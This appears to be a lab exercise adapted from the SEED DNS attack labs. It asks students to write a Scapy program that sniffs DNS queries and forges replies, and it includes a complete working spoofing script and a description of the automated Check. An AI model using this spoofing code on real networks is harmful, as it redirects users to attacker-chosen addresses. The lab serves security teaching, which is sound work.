When a user types a web site's name (a host name, such as `www.example.com`) into a web browser, the user's computer asks the local DNS server for the host name's IP address. An attacker can sniff that DNS request, at once create a fake DNS response, and send it back to the user machine. If the fake reply arrives before the real one, the user machine accepts it.

Write a program that launches this attack, in the `seed@VM` tab. Here is a code skeleton. The Guideline at the end of this task has an example of a DNS packet with several types of record, and the SEED book has detailed guidelines.

```python
#!/usr/bin/env python3
from scapy.all import *
import sys

NS_NAME = "example.com"

def spoof_dns(pkt):
  if (DNS in pkt and NS_NAME in pkt[DNS].qd.qname.decode('utf-8')):
    print(pkt.sprintf("{DNS: %IP.src% --> %IP.dst%: %DNS.id%}"))

    ip = IP(...)           # Create an IP object
    udp = UDP(...)         # Create a UPD object
    Anssec = DNSRR(...)    # Create an answer record
    dns = DNS(...)         # Create a DNS object
    spoofpkt = ip/udp/dns  # Assemble the spoofed DNS packet
    send(spoofpkt)

myFilter = "..."    # Set the filter
pkt=sniff(iface='seednet', filter=myFilter, prn=spoof_dns)
```

On the user machine, `dig` stands in for the user. It makes the user machine send a DNS query to the local DNS server. If the server's cache does not hold the answer, the server then sends its own query to the authoritative name server of the `example.com` domain.

1. In the `user` tab, run `dig www.example.com` to see the answer before the attack.
2. In the `local-server` tab, empty the local DNS server's cache with `rndc flush`. If the cache holds the answer, the local DNS server replies faster than your spoofed reply can, and your attack cannot succeed.
3. Start your program in the `seed@VM` tab with `sudo python3`, and leave it running.
4. In the `user` tab, run `dig www.example.com` again. If your attack works, the reply shows your spoofed information.

> **Questions:** How does the reply after the attack differ from the one before? Which fields of the user's query did your reply have to copy for the user machine to accept it? Compare with [Forging a reply](#concepts-forging-a-reply).

> **Differs from SEED:** SEED's `iface` is `br-43d947d991eb`; here it is `seednet`. SEED has a "potential issue": sniffing and spoofing in containers can be so slow that the spoofed packets arrive later than the real one, and SEED then slows the router's outgoing traffic with `tc qdisc add dev eth0 root netem delay 100ms`. This kernel has no `tc netem`, so there is no such command. Instead, the stand-in server of `example.com` (`10.8.0.23`) holds each answer back for 400 ms, so that your program, which needs about 150 ms in this emulated machine, can win the race. The other stand-in servers (the root and `com`) answer at once.

### Guideline

You use Scapy in several tasks of this lab. This sample code sniffs a DNS query, then spoofs a DNS reply with one record in the Answer section, two in the Authority section and two in the Additional section. The code is `dns_sniff_spoof.py`, in the `volumes` folder of your lab files (`~/lab/volumes`).

```python
#!/usr/bin/env python3
from scapy.all import *

def spoof_dns(pkt):
  if (DNS in pkt and 'www.example.net' in pkt[DNS].qd.qname.decode('utf-8')):

    # Swap the source and destination IP address
    IPpkt = IP(dst=pkt[IP].src, src=pkt[IP].dst)

    # Swap the source and destination port number
    UDPpkt = UDP(dport=pkt[UDP].sport, sport=53)

    # The Answer Section
    Anssec = DNSRR(rrname=pkt[DNS].qd.qname, type='A',
                 ttl=259200, rdata='10.0.2.5')

    # The Authority Section
    NSsec1 = DNSRR(rrname='example.net', type='NS',
                   ttl=259200, rdata='ns1.example.net')
    NSsec2 = DNSRR(rrname='example.net', type='NS',
                   ttl=259200, rdata='ns2.example.net')

    # The Additional Section
    Addsec1 = DNSRR(rrname='ns1.example.net', type='A',
                    ttl=259200, rdata='1.2.3.4')
    Addsec2 = DNSRR(rrname='ns2.example.net', type='A',
                    ttl=259200, rdata='5.6.7.8')

    # Construct the DNS packet
    DNSpkt = DNS(id=pkt[DNS].id, qd=pkt[DNS].qd, aa=1, rd=0, qr=1,  # (1)
                 qdcount=1, ancount=1, nscount=2, arcount=2,
                 an=Anssec, ns=NSsec1/NSsec2, ar=Addsec1/Addsec2)

    # Construct the entire IP packet and send it out
    spoofpkt = IPpkt/UDPpkt/DNSpkt
    send(spoofpkt)

# Sniff UDP query packets and invoke spoof_dns().
f = 'udp and dst port 53'
pkt = sniff(iface='seednet', filter=f, prn=spoof_dns)               # (2)
```

The interface name in line (2) is `seednet`. Line (1) builds the DNS payload: the DNS header and data. Its fields are:

- `id`: Transaction ID; the same as in the request.
- `qd`: Query Domain; the same as in the request.
- `aa`: Authoritative answer (1 means that the answer contains an authoritative answer).
- `rd`: Recursion Desired (0 means to disable recursive queries).
- `qr`: Query Response bit (1 means response).
- `qdcount`: number of query domains.
- `ancount`: number of records in the Answer section.
- `nscount`: number of records in the Authority section.
- `arcount`: number of records in the Additional section.
- `an`: Answer section.
- `ns`: Authority section.
- `ar`: Additional section.

> **Check:** the Check sends a query for `www.example.com` from `user` to the local DNS server, `10.9.0.53`, and passes when the answer is an address that is not the real one, while your program runs. So keep your program running when you press Check. If the local server's cache already holds the answer, it replies from the cache, so the Check also asks for another name under `example.com`, which the real server does not have and the cache does not hold. For the Check to see the attack, `local-server` and `user` must be as the lab made them.
